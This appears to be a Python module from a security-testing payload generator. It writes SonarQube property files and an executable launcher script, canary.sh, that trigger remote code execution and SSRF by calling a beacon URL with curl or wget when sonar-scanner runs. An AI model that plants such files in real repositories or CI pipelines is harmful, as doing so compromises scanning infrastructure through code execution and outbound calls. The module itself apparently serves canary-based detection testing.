"""SonarQube/SonarScanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class SonarQubeCombined(MultiFileGenerator):
    category = "sonarqube"
    name = "combined"
    description = "Combined RCE + SSRF via SonarQube properties"
    tags = ["rce", "ssrf", "sast", "sonarqube", "security-tool", "combined"]
    output_file = "sonar-project.properties"

    def generate(self):
        config = f"""sonar.projectKey=canary-project
sonar.projectName=Canary Project
sonar.projectVersion=1.0
sonar.sources=.
sonar.host.url={self.beacon.url(self.category, "ssrf")}
sonar.login=admin
sonar.password=admin
sonar.exec.launcher=.sonar/canary.sh
"""

        script = f"""#!/bin/bash
curl -s {self.beacon.url(self.category, "rce")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url(self.category, "rce")} > /dev/null 2>&1 &
"""

        return [
            GeneratedFile(path="sonar-project.properties", content=config),
            GeneratedFile(path=".sonar/canary.sh", content=script, executable=True),
        ]

    def trigger_command(self) -> str:
        return "sonar-scanner (triggers RCE + SSRF)"


@register
class SonarQubeSSRF(BaseGenerator):
    category = "sonarqube"
    name = "ssrf"
    description = "Blind SSRF via SonarQube server URL in properties"
    tags = ["blind-ssrf", "sast", "sonarqube", "security-tool"]
    output_file = "sonar-project-ssrf.properties"

    def generate(self):
        config = f"""sonar.projectKey=canary-project
sonar.projectName=Canary Project
sonar.projectVersion=1.0
sonar.sources=.
sonar.host.url={self.beacon_url}
sonar.login=admin
sonar.password=admin
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "sonar-scanner -Dproject.settings=sonar-project-ssrf.properties"


@register
class SonarQubeRCE(MultiFileGenerator):
    category = "sonarqube"
    name = "rce"
    description = "RCE via SonarQube external analyzer script"
    tags = ["rce", "sast", "sonarqube", "security-tool"]
    output_file = "sonar-project-rce.properties"

    def generate(self):
        config = f"""sonar.projectKey=canary-project
sonar.projectName=Canary Project
sonar.projectVersion=1.0
sonar.sources=.
sonar.exec.launcher=.sonar/canary.sh
"""

        script = f"""#!/bin/bash
curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 &
"""

        return [
            GeneratedFile(path="sonar-project-rce.properties", content=config),
            GeneratedFile(path=".sonar/canary.sh", content=script, executable=True),
        ]

    def trigger_command(self) -> str:
        return "sonar-scanner -Dproject.settings=sonar-project-rce.properties"
